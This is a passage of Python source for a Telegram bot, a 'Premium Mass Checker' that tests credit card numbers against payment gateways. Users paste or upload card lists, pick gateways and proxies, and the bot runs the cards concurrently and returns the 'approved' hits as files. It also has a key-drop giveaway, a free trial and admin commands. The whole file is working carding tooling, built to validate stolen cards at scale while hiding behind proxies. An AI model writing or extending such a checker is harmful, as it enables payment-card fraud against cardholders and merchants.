        recent = "\n".join(self.recent_hits) or "—"; first = f"<code>{self.approved[0]}</code>" if self.approved else "—"
        return (
            f"💎 <b>{BOT_NAME} — MASS RUN</b>\n"
            f"<code>{bar}</code> <b>{pct:.1f}%</b>\n"
            f"📊 Processed: <b>{self.done}</b> / {self.total_checks}\n"
            f"✅ Approved: <b>{len(self.approved)}</b>\n❌ Declined: <b>{self.declined}</b>\n⚠️ Errors: <b>{self.errors}</b>\n"
            f"⚡ CPM: <b>{self.cpm()}</b>  ⏳ ETA: <b>{self.eta()}</b>\n🎯 First Hit: {first}\n🕒 Recent Hits:\n{recent}"
            f"{FOOTER}"
        )

    def save_hits(self) -> Optional[str]:
        if not self.approved: return None
        path = os.path.join(HITS_DIR, f"ultra_hits_{self.user_id}_{int(self.start)}.txt")
        with open(path, "w", encoding="utf-8") as f: f.write("\n".join(self.hit_lines))
        return path

    def save_json(self) -> Optional[str]:
        if not self.approved: return None
        path = os.path.join(HITS_DIR, f"ultra_hits_{self.user_id}_{int(self.start)}.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"user_id":self.user_id,"started":self.start,"total":self.total_checks,
                       "approved":len(self.approved),"declined":self.declined,"errors":self.errors,
                       "hits":self.hit_lines}, f, indent=2)
        return path

MASS_SESSIONS: Dict[int, MassSession] = {}

# ─────────────────────────────────────────────────────────────
# AUTO DROP SCHEDULER
# ─────────────────────────────────────────────────────────────
_drop_task: Optional[asyncio.Task] = None

async def auto_drop_scheduler(bot):
    if not AUTO_DROP_ENABLED: return
    if DROP_STATE.get("next_drop_ts", 0) <= time.time():
        keys = run_drop_cycle(force=True)
        if keys: log.info("Initial drop: %d keys", len(keys))
    while True:
        try:
            next_ts = DROP_STATE.get("next_drop_ts", 0)
            wait = max(0, next_ts - time.time())
            await asyncio.sleep(min(wait, 3600))
            if time.time() >= DROP_STATE.get("next_drop_ts", 0):
                keys = run_drop_cycle(force=True)
                if keys: log.info("Auto drop cycle #%d: %d keys", DROP_STATE["cycle"], len(keys))
        except asyncio.CancelledError: break
        except Exception as e:
            log.error("scheduler error: %s", e); await asyncio.sleep(60)

# ─────────────────────────────────────────────────────────────
# PREMIUM UI
# ─────────────────────────────────────────────────────────────
def premium_header() -> str:
    return (
        "╔══════════════════════════════╗\n"
        f"║  💎 <b>{BOT_NAME}</b>  💎\n"
        "║  <i>Premium Mass Checker</i>\n"
        f"║  Made by {OWNER}\n"
        "╚══════════════════════════════╝\n"
    )

GUIDE_TEXT = (
    f"{premium_header()}\n"
    "🎁 <b>AUTO KEY DROP</b>\n"
    f"• Every {AUTO_DROP_INTERVAL_HOURS}h → {AUTO_DROP_KEY_COUNT} fresh keys\n"
    f"• Each key valid: {AUTO_DROP_KEY_TTL_HOURS}h\n"
    "• <b>/key</b> — claim free key (1 per cycle)\n"
    "• <b>/stock</b> — live stock\n"
    "• <b>/mykey</b> — key status\n\n"
    f"🆓 <b>FREE TRIAL: {FREE_CC_LIMIT} CC</b>\n"
    "Bina key ke 5 CC free.\n\n"
    "➊ <b>Single</b>: <code>/chk 4111111111111111|12|28|123</code>\n"
    "➋ <b>Mass</b>: paste multiple lines ya .txt file\n"
    "➌ <b>Gateways</b>: <code>dr</code> • <code>woo</code> • <code>ady</code>\n"
    "➍ <b>Proxy</b>: <code>/setproxy host:port:user:pass</code>\n"
    "➎ <b>Filter</b>: <code>/filter visa</code>\n"
    "➏ <b>Speed</b>: <code>/setworkers 8</code>\n"
    "➐ <b>Control</b>: <code>/stop</code> • <code>/stats</code> • <code>/hits</code> • <code>/export</code>\n\n"
    "💡 Format: <code>CC|MM|YY|CVC</code> ya <code>CC|MM|YYYY|CVC</code>"
    f"{FOOTER}"
)

def premium_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🎁 Claim Key", callback_data="claim_key"),
         InlineKeyboardButton("📦 Stock", callback_data="stock")],
        [InlineKeyboardButton("📖 Guide", callback_data="guide"),
         InlineKeyboardButton("📊 My Stats", callback_data="mystats")],
        [InlineKeyboardButton("🚀 Single Check", callback_data="ex_single"),
         InlineKeyboardButton("📦 Mass Check", callback_data="ex_mass")],
        [InlineKeyboardButton("🌐 Gateways", callback_data="gws"),
         InlineKeyboardButton("⚙️ Setup", callback_data="ex_setup")]
    ])

# ─────────────────────────────────────────────────────────────
# USER COMMANDS
# ─────────────────────────────────────────────────────────────
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    txt = (
        f"{premium_header()}\n"
        f"{free_status_line(uid)}\n{stock_line()}\n\n"
        "🚀 <b>Multi-Gateway CC Checker</b>\n"
        "• Single check → /chk\n"
        "• Mass check → paste cards or .txt file\n"
        "• Auto key → /key (every 5h, 10 keys)\n"
        "• Guide → /guide\n\n"
        "💎 Premium by " + OWNER + FOOTER
    )
    await update.effective_message.reply_text(txt, parse_mode="HTML", reply_markup=premium_kb())

async def cmd_guide(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(GUIDE_TEXT, parse_mode="HTML", reply_markup=premium_kb())

async def cmd_key(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    existing = user_active_key(uid)
    if existing:
        info = KEYS[existing]
        await update.effective_message.reply_text(
            f"💎 <b>Already key hai</b>\n\n🔑 <code>{existing}</code>\n⏳ Valid: <b>{time_left_str(info['expires'])}</b>\n\n{stock_line()}{FOOTER}",
            parse_mode="HTML")
        return
    ok, msg = claim_public_key(uid)
    if ok:
        st = get_state(uid); st["last_cycle_claimed"] = DROP_STATE.get("cycle", 0); save_state(USER_STATE)
        await update.effective_message.reply_text(msg + f"\n\n{stock_line()}{FOOTER}", parse_mode="HTML")
    else:
        await update.effective_message.reply_text(msg + FOOTER, parse_mode="HTML")

async def cmd_stock(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(
        f"📦 <b>Drop Cycle #{DROP_STATE.get('cycle',0)}</b>\n\n{stock_line()}\n\n"
        f"🕒 Interval: {AUTO_DROP_INTERVAL_HOURS}h\n🔑 Keys/cycle: {AUTO_DROP_KEY_COUNT}\n"
        f"⏳ Key TTL: {AUTO_DROP_KEY_TTL_HOURS}h\n\nClaim: /key{FOOTER}", parse_mode="HTML")

async def cmd_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text("Usage: <code>/redeem ULTRA-XXXX-XXXX-XXXX</code>", parse_mode="HTML"); return
    key = ctx.args[0].strip().upper()
    ok, msg = redeem_key(key, update.effective_user.id)
    await update.effective_message.reply_text(msg + FOOTER, parse_mode="HTML")

async def cmd_mykey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    key = user_active_key(uid)
    if not key:
        await update.effective_message.reply_text(
            f"🔒 Koi active key nahi\n\n{free_status_line(uid)}\n{stock_line()}\n\n➡️ /key — free key claim{FOOTER}",
            parse_mode="HTML")
        return
    info = KEYS[key]
    src = "Auto Drop" if info.get("auto_drop") else "Manual"
    await update.effective_message.reply_text(
        f"💎 <b>Your Key</b>\n\n🔑 <code>{key}</code>\nSource: {src}\n"
        f"⏳ Valid: <b>{time_left_str(info['expires'])}</b>\n"
        f"📅 Created: {datetime.fromtimestamp(info['created']).strftime('%Y-%m-%d %H:%M')}\n\n"
        f"{free_status_line(uid)}\n{stock_line()}{FOOTER}", parse_mode="HTML")

async def cmd_gateways(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    st = get_state(update.effective_user.id)
    lines = ["💎 <b>Available Gateways</b>"]
    for k, v in GATEWAYS.items():
        active = "✅" if k in st["gateways"] else "❌"
        lines.append(f"• {active} <code>{k}</code> — {v.NAME}")
    lines.append("\nSet: <code>/setgateway dr,woo,ady</code>")
    await update.effective_message.reply_text("\n".join(lines) + FOOTER, parse_mode="HTML")

async def cmd_mystats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    st = get_state(update.effective_user.id); uid = update.effective_user.id
    key = user_active_key(uid)
    key_str = f"<code>{key}</code> ({time_left_str(KEYS[key]['expires'])})" if key else "<i>none</i>"
    await update.effective_message.reply_text(
        f"💎 <b>Your Stats</b>\n\n👤 UID: <code>{uid}</code>\n🔑 Key: {key_str}\n{free_status_line(uid)}\n"
        f"🚀 Checks: <b>{st['total_checks']}</b> | ✅ Hits: <b>{st['total_approved']}</b>\n"
        f"📦 Sessions: <b>{st['sessions']}</b> | ⚙️ Workers: <b>{st['workers']}</b>\n"
        f"🌐 Gateways: <b>{', '.join(st['gateways'])}</b>\n"
        f"🔍 Filter: <b>{st['filter'] or 'none'}</b> | 🌍 Proxy: <b>{'yes' if st['proxy'] else 'no'}</b>{FOOTER}",
        parse_mode="HTML")

async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw = " ".join(ctx.args) if ctx.args else ""
    if not raw:
        await update.effective_message.reply_text("Usage: /chk CC|MM|YY|CVC [gateway]"); return
    parts = raw.rsplit(None, 1); gw_key = None
    if len(parts) == 2 and parts[1].lower() in GATEWAYS: raw, gw_key = parts[0], parts[1].lower()
    await do_single_check(update, raw, gw_key)

async def do_single_check(update: Update, raw: str, gw_key: Optional[str]):
    card = parse_card(raw)
    if not card:
        await update.effective_message.reply_text("❌ Invalid card format. Use CC|MM|YY|CVC"); return
    uid = update.effective_user.id
    allowed, reason, rem = check_access(uid, 1)
    if not allowed:
        await update.effective_message.reply_text(
            f"🚫 <b>FREE LIMIT REACHED</b>\n\n➡️ /key — free daily key\n{stock_line()}{FOOTER}", parse_mode="HTML")
        return
    st = get_state(uid)
    gw_list = {gw_key: GATEWAYS[gw_key]} if gw_key else {k: GATEWAYS[k] for k in st["gateways"]}
    msg = await update.effective_message.reply_text(f"🔍 Checking BIN <code>{card['bin']}</code> ({card['brand']})...", parse_mode="HTML")
    out = []
    for gk, gcls in gw_list.items():
        t0 = time.time()
        try:
            res = await check_one(gcls, card, st["proxy"])
            ms = int((time.time()-t0)*1000)
            icon = "✅" if res.get("status") == "APPROVED" else "❌"
            out.append(
                f"{icon} <b>{res.get('status')}</b>\n💳 <code>{card['raw']}</code>\n"
                f"🏷 Brand: {card['brand']} | Luhn: {'✅' if card['luhn'] else '❌'}\n"
                f"🌐 GW: <code>{res.get('gateway')}</code>\n💬 {res.get('message','')[:180]}\n⏱ {ms} ms")
            st["total_checks"] += 1
            if res.get("status") == "APPROVED": st["total_approved"] += 1
        except Exception as e: out.append(f"⚠️ {gk}: {e}")
    consume_free(uid, 1); save_state(USER_STATE)
    out.append(f"\n{free_status_line(uid)}" + FOOTER)
    try: await msg.edit_text("\n\n".join(out), parse_mode="HTML")
    except Exception: pass

async def cmd_mass(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.effective_message.reply_text(
        f"📥 <b>Mass Mode</b>\n\n"
        "• Multiple lines paste karo\n• Ya .txt file bhejo (10,000 tak)\n"
        "• Free: max 5 cards\n• Key holders: unlimited\n\n"
        f"➡️ /key — free key claim\n➡️ /stop — cancel{FOOTER}", parse_mode="HTML")

async def _run_mass_session(update: Update, cards: List[dict], gateways: List[str]):
    user_id = update.effective_user.id; st = get_state(user_id)
    if st.get("banned"):
        await update.effective_message.reply_text("🚫 You are banned."); return
    allowed, reason, rem = check_access(user_id, len(cards))
    if not allowed:
        if reason == "free_limit_reached":
            await update.effective_message.reply_text(
                f"🚫 <b>FREE LIMIT REACHED</b>\n\n➡️ /key — free key\n{stock_line()}{FOOTER}", parse_mode="HTML")
        elif reason.startswith("only_"):
            await update.effective_message.reply_text(
                f"⚠️ Free trial mein sirf <b>{rem}</b> card(s) bache.\nAapne {len(cards)} bheje.\n"
                f"Kam bhejo ya /key se free key claim karo.{FOOTER}", parse_mode="HTML")
        return
    existing = MASS_SESSIONS.get(user_id)
    if existing and not existing.cancelled and existing.done < existing.total_checks:
        await update.effective_message.reply_text("⚠️ Mass session already chal raha hai. /stop karo."); return
    if not cards:
        await update.effective_message.reply_text("❌ No valid cards."); return

    session = MassSession(user_id, cards, gateways, st["proxy"], st["filter"])
    MASS_SESSIONS[user_id] = session
    st["sessions"] += 1; save_state(USER_STATE)
    dash_msg = await update.effective_message.reply_text(session.dashboard(), parse_mode="HTML")
    session.dash_msg = dash_msg

    async def progress_updater():
        while not session.cancelled and session.done < session.total_checks:
            await asyncio.sleep(MASS_UPDATE_INTERVAL)
            try: await dash_msg.edit_text(session.dashboard(), parse_mode="HTML")
            except Exception: pass
        try: await dash_msg.edit_text(session.dashboard() + "\n\n<b>✅ COMPLETE</b>", parse_mode="HTML")
        except Exception: pass

    updater_task = asyncio.create_task(progress_updater())
    sem = asyncio.Semaphore(st["workers"])

    async def worker(card: dict, gk: str):
        if session.cancelled: return
        async with sem:
            if session.cancelled: return
            gcls = GATEWAYS[gk]
            try:
                res = await check_one(gcls, card, st["proxy"])
                async with session.lock:
                    session.done += 1; st["total_checks"] += 1
                    if res.get("status") == "APPROVED":
                        if st["filter"] and card["brand"] != st["filter"]: session.declined += 1
                        else:
                            session.approved.append(card['masked']); st["total_approved"] += 1
                            session.hit_lines.append(f"[{res.get('gateway')}] {card['raw']} → {res.get('message','')[:80]}")
                            session.recent_hits.append(f"✅ {card['raw']} <i>({res.get('gateway')})</i>")
                    else: session.declined += 1
            except Exception:
                async with session.lock: session.done += 1; session.errors += 1
            await asyncio.sleep(QUEUE_DELAY)

    tasks = []
    for card in cards:
        if session.cancelled: break
        for gk in gateways: tasks.append(asyncio.create_task(worker(card, gk)))
    await asyncio.gather(*tasks, return_exceptions=True)
    await updater_task; save_state(USER_STATE)
    consume_free(user_id, len(cards))

    path = session.save_hits()
    summary = (
        f"💎 <b>{BOT_NAME} — COMPLETE</b>\n📊 Total: <b>{session.total_checks}</b>\n"
        f"✅ Approved: <b>{len(session.approved)}</b>\n❌ Declined: <b>{session.declined}</b>\n"
        f"⚠️ Errors: <b>{session.errors}</b>\n⏱ Time: <b>{int(time.time()-session.start)}s</b>\n\n"
        f"{free_status_line(user_id)}"
    )
    if path: summary += f"\n📁 Hits: <code>{path}</code>"
    summary += FOOTER
    await update.effective_message.reply_text(summary, parse_mode="HTML")
    if path and os.path.exists(path):
        try:
            with open(path, "rb") as f: await update.effective_message.reply_document(f, caption=f"🎯 Approved hits — {OWNER}")
        except Exception: pass

async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = MASS_SESSIONS.get(update.effective_user.id)
    if not s:
        await update.effective_message.reply_text("No active mass session."); return
    s.cancelled = True
    await update.effective_message.reply_text("🛑 Cancel requested...")

async def cmd_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = MASS_SESSIONS.get(update.effective_user.id)
    if not s:
        await update.effective_message.reply_text("No session found."); return
    await update.effective_message.reply_text(s.dashboard(), parse_mode="HTML")

async def cmd_hits(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = MASS_SESSIONS.get(update.effective_user.id)
    if not s or not s.approved:
        await update.effective_message.reply_text("No hits yet."); return
    path = s.save_hits()
    if path and os.path.exists(path):
        with open(path, "rb") as f: await update.effective_message.reply_document(f, caption=f"🎯 Approved hits — {OWNER}")

async def cmd_export(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = MASS_SESSIONS.get(update.effective_user.id)
    if not s or not s.approved:
        await update.effective_message.reply_text("No hits yet."); return
    path = s.save_json()
    if path and os.path.exists(path):
        with open(path, "rb") as f: await update.effective_message.reply_document(f, caption=f"📦 JSON export — {OWNER}")

async def cmd_setgateway(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /setgateway dr,woo,ady"); return
    keys = [x.strip().lower() for x in ctx.args[0].split(",") if x.strip()]
    valid = [k for k in keys if k in GATEWAYS]
    if not valid:
        await update.effective_message.reply_text("No valid gateway keys."); return
    st = get_state(update.effective_user.id); st["gateways"] = valid; save_state(USER_STATE)
    await update.effective_message.reply_text(f"✅ Gateways: {', '.join(valid)}")

async def cmd_setproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /setproxy host:port:user:pass"); return
    p = normalize_proxy(" ".join(ctx.args))
    if not p:
        await update.effective_message.reply_text("❌ Invalid proxy format"); return
    st = get_state(update.effective_user.id); st["proxy"] = p; save_state(USER_STATE)
    await update.effective_message.reply_text(f"✅ Proxy: {p['url']}")

async def cmd_clearproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    st = get_state(update.effective_user.id); st["proxy"] = None; save_state(USER_STATE)
    await update.effective_message.reply_text("✅ Proxy cleared")

async def cmd_setworkers(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text(f"Usage: /setworkers 1-{MAX_WORKERS}"); return
    try:
        n = int(ctx.args[0])
        if not 1 <= n <= MAX_WORKERS: raise ValueError
    except ValueError:
        await update.effective_message.reply_text(f"❌ 1-{MAX_WORKERS}"); return
    st = get_state(update.effective_user.id); st["workers"] = n; save_state(USER_STATE)
    await update.effective_message.reply_text(f"✅ Workers: {n}")

async def cmd_bin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /bin 411111"); return
    b = ctx.args[0].replace(" ", "")
    if len(b) < 4 or not b.isdigit():
        await update.effective_message.reply_text("❌ Give 4-6 digits"); return
    await update.effective_message.reply_text(f"BIN <code>{b}</code> — <b>{detect_brand(b)}</b>", parse_mode="HTML")

async def cmd_filter(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /filter visa|mc|amex|..."); return
    st = get_state(update.effective_user.id); st["filter"] = ctx.args[0].lower(); save_state(USER_STATE)
    await update.effective_message.reply_text(f"✅ Filter: {st['filter']}")

async def cmd_clearfilter(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    st = get_state(update.effective_user.id); st["filter"] = None; save_state(USER_STATE)
    await update.effective_message.reply_text("✅ Filter cleared")

async def msg_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = update.effective_message.text or ""
    cards = parse_many(text)
    if not cards: return
    allowed, reason, rem = check_access(uid, len(cards))
    if not allowed:
        if reason == "free_limit_reached":
            await update.effective_message.reply_text(
                f"🚫 <b>FREE LIMIT REACHED</b>\n\n➡️ /key — free key\n{stock_line()}{FOOTER}", parse_mode="HTML")
        elif reason.startswith("only_"):
            await update.effective_message.reply_text(
                f"⚠️ Free mein sirf <b>{rem}</b> card(s) bache.\nAapne {len(cards)} bheje.\n"
                f"Kam bhejo ya /key se free key claim karo.{FOOTER}", parse_mode="HTML")
        return
    if len(cards) == 1:
        await do_single_check(update, cards[0]["raw"], None)
    else:
        st = get_state(uid); await _run_mass_session(update, cards, st["gateways"])

async def doc_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    doc = update.effective_message.document
    if not doc: return
    if doc.file_size and doc.file_size > 15 * 1024 * 1024:
        await update.effective_message.reply_text("⚠️ File too large (max 15MB)"); return
    f = await doc.get_file(); local_path = f"mass_{doc.file_id}.txt"; await f.download_to_drive(local_path)
    try:
        with open(local_path, "r", encoding="utf-8", errors="ignore") as fh: text = fh.read()
    finally:
        try: os.remove(local_path)
        except: pass
    cards = parse_many(text)
    if not cards:
        await update.effective_message.reply_text("❌ No valid cards in file."); return
    allowed, reason, rem = check_access(uid, len(cards))
    if not allowed:
        await update.effective_message.reply_text(
            f"🚫 Free limit — {stock_line()}\n➡️ /key{FOOTER}", parse_mode="HTML"); return
    await update.effective_message.reply_text(f"📊 Parsed {len(cards)} cards, starting...")
    st = get_state(uid); await _run_mass_session(update, cards, st["gateways"])

async def btn_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    if q.data == "claim_key": await cmd_key(update, ctx)
    elif q.data == "stock": await cmd_stock(update, ctx)
    elif q.data == "guide":
        await q.edit_message_text(GUIDE_TEXT, parse_mode="HTML", reply_markup=premium_kb())
    elif q.data == "gws": await cmd_gateways(update, ctx)
    elif q.data == "mystats": await cmd_mystats(update, ctx)
    elif q.data == "ex_single":
        await q.edit_message_text(
            "💎 <b>Single Check</b>\n\n"
            "<code>/chk 4111111111111111|12|28|123</code>\n"
            "<code>/chk 4111111111111111|12|28|123 dr</code>\n\n"
            "Ya card paste karo." + FOOTER, parse_mode="HTML", reply_markup=premium_kb())
    elif q.data == "ex_mass":
        await q.edit_message_text(
            "💎 <b>Mass Check</b>\n\n"
            "<code>4111111111111111|12|28|123\n"
            "5500000000000004|11|27|456</code>\n\n"
            "Ya .txt file bhejo.\n⚠️ Free: max 5. Key: unlimited." + FOOTER,
            parse_mode="HTML", reply_markup=premium_kb())
    elif q.data == "ex_setup":
        await q.edit_message_text(
            "⚙️ <b>Setup</b>\n\n"
            "🌐 <code>/setproxy 1.2.3.4:8080:u:p</code>\n"
            "⚡ <code>/setworkers 8</code>\n"
            "🌐 <code>/setgateway dr,woo</code>\n"
            "🔍 <code>/filter visa</code>" + FOOTER, parse_mode="HTML", reply_markup=premium_kb())

# ─────────────────────────────────────────────────────────────
# ADMIN COMMANDS
# ─────────────────────────────────────────────────────────────
async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.effective_message.reply_text("🔒 Admin only."); return
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /genkey <days> [count]"); return
    try:
        days = int(ctx.args[0]); count = int(ctx.args[1]) if len(ctx.args) > 1 else 1
        if days < 1 or days > 3650 or count < 1 or count > 50: raise ValueError
    except ValueError:
        await update.effective_message.reply_text("❌ Days 1-3650, count 1-50"); return
    keys = [create_key(days=days) for _ in range(count)]
    lines = [f"✅ <b>Generated {count} key(s) — {days} day(s)</b>\n"]
    for k in keys: lines.append(f"<code>{k}</code>")
    await update.effective_message.reply_text("\n".join(lines) + FOOTER, parse_mode="HTML")

async def cmd_dropnow(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    keys = run_drop_cycle(force=True)
    lines = [f"✅ <b>Force Drop Cycle #{DROP_STATE['cycle']}</b>\n",
             f"Generated {len(keys)} keys ({AUTO_DROP_KEY_TTL_HOURS}h valid)\n"]
    for k in keys[:20]: lines.append(f"<code>{k}</code>")
    if len(keys) > 20: lines.append(f"... +{len(keys)-20} more")
    lines.append(f"\n{stock_line()}{FOOTER}")
    await update.effective_message.reply_text("\n".join(lines), parse_mode="HTML")

async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    if not KEYS:
        await update.effective_message.reply_text("No active keys."); return
    lines = [f"💎 <b>Active Keys ({len(KEYS)})</b>"]
    for k, info in list(KEYS.items())[:50]:
        left = time_left_str(info["expires"]); used = info.get("used_by")
        used_str = f"uid:{used}" if used else "unused"
        src = "auto" if info.get("auto_drop") else "manual"
        lines.append(f"• <code>{k}</code> — {left} — {used_str} — {src}")
    await update.effective_message.reply_text("\n".join(lines) + FOOTER, parse_mode="HTML")

async def cmd_revokekey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    key = ctx.args[0].strip().upper()
    if revoke_key(key):
        await update.effective_message.reply_text(f"✅ Key revoked: <code>{key}</code>", parse_mode="HTML")
    else:
        await update.effective_message.reply_text("❌ Key not found.")

async def cmd_revokeuser(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    try:
        uid = int(ctx.args[0]); n = revoke_user_keys(uid)
        await update.effective_message.reply_text(f"✅ Revoked {n} key(s) from uid {uid}")
    except ValueError:
        await update.effective_message.reply_text("Invalid UID")

async def cmd_resetfree(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    try:
        uid = int(ctx.args[0]); st = get_state(uid); st["free_used"] = 0; save_state(USER_STATE)
        await update.effective_message.reply_text(f"✅ Free counter reset for uid {uid}")
    except ValueError:
        await update.effective_message.reply_text("Invalid UID")

async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    if not ctx.args:
        await update.effective_message.reply_text("Usage: /broadcast message"); return
    msg = " ".join(ctx.args); count = 0
    for uid in list(USER_STATE.keys()):
        try:
            await ctx.bot.send_message(uid, f"📢 <b>Broadcast:</b>\n{msg}{FOOTER}", parse_mode="HTML"); count += 1
        except Exception: pass
    await update.effective_message.reply_text(f"✅ Sent to {count} users")

async def cmd_users(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    lines = [f"💎 <b>Users ({len(USER_STATE)})</b>"]
    for uid, st in list(USER_STATE.items())[:50]:
        key = user_active_key(uid); kstr = time_left_str(KEYS[key]['expires']) if key else "none"
        lines.append(f"• <code>{uid}</code> — free:{st.get('free_used',0)}/{FREE_CC_LIMIT}, hits:{st['total_approved']}, key:{kstr}")
    await update.effective_message.reply_text("\n".join(lines) + FOOTER, parse_mode="HTML")

async def cmd_ban(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    try:
        uid = int(ctx.args[0]); st = get_state(uid); st["banned"] = True; save_state(USER_STATE)
        await update.effective_message.reply_text(f"🚫 User {uid} banned")
    except ValueError: await update.effective_message.reply_text("Invalid UID")

async def cmd_unban(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id) or not ctx.args: return
    try:
        uid = int(ctx.args[0]); st = get_state(uid); st["banned"] = False; save_state(USER_STATE)
        await update.effective_message.reply_text(f"✅ User {uid} unbanned")
    except ValueError: await update.effective_message.reply_text("Invalid UID")

async def cmd_adminstats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id): return
    total_c = sum(st["total_checks"] for st in USER_STATE.values())
    total_a = sum(st["total_approved"] for st in USER_STATE.values())
    await update.effective_message.reply_text(
        f"💎 <b>Admin Stats</b>\n👥 Users: <b>{len(USER_STATE)}</b>\n"
        f"🚀 Checks: <b>{total_c}</b> | ✅ Approved: <b>{total_a}</b>\n"
        f"🔑 Active Keys: <b>{len(KEYS)}</b>\n"
        f"📦 Drop Cycle: <b>#{DROP_STATE.get('cycle',0)}</b>\n{stock_line()}{FOOTER}", parse_mode="HTML")

# ─────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────
async def post_init(app: Application):
    global _drop_task
    _drop_task = asyncio.create_task(auto_drop_scheduler(app.bot))
    log.info("💎 %s bot running — Made by %s", BOT_NAME, OWNER)

def main():
    if not BOT_TOKEN or BOT_TOKEN == "PUT_YOUR_BOT_TOKEN_HERE":
        print("ERROR: set BOT_TOKEN env var"); sys.exit(1)
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_start))

    for cmd, fn in [("guide", cmd_guide), ("key", cmd_key), ("claim", cmd_key),
                    ("stock", cmd_stock), ("redeem", cmd_redeem), ("mykey", cmd_mykey),
                    ("gateways", cmd_gateways), ("mystats", cmd_mystats),
                    ("bin", cmd_bin), ("mass", cmd_mass)]:
        app.add_handler(CommandHandler(cmd, fn))

    for cmd, fn in [("chk", cmd_chk), ("stop", cmd_stop), ("stats", cmd_stats),
                    ("hits", cmd_hits), ("export", cmd_export),
                    ("setgateway", cmd_setgateway), ("setproxy", cmd_setproxy),
                    ("clearproxy", cmd_clearproxy), ("setworkers", cmd_setworkers),
                    ("filter", cmd_filter), ("clearfilter", cmd_clearfilter)]:
        app.add_handler(CommandHandler(cmd, fn))

    for cmd, fn in [("genkey", cmd_genkey), ("dropnow", cmd_dropnow),
                    ("keys", cmd_keys), ("revokekey", cmd_revokekey),
                    ("revokeuser", cmd_revokeuser), ("resetfree", cmd_resetfree),
                    ("broadcast", cmd_broadcast), ("users", cmd_users),
                    ("ban", cmd_ban), ("unban", cmd_unban),
                    ("adminstats", cmd_adminstats)]:
        app.add_handler(CommandHandler(cmd, fn))

    app.add_handler(CallbackQueryHandler(btn_handler))
    app.add_handler(MessageHandler(filters.Document.ALL, doc_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, msg_handler))

    print(f"💎 {BOT_NAME} — Premium Edition by {OWNER}")
    app.run_polling(allowed_updates=["message", "callback_query"])

if __name__ == "__main__":
    main()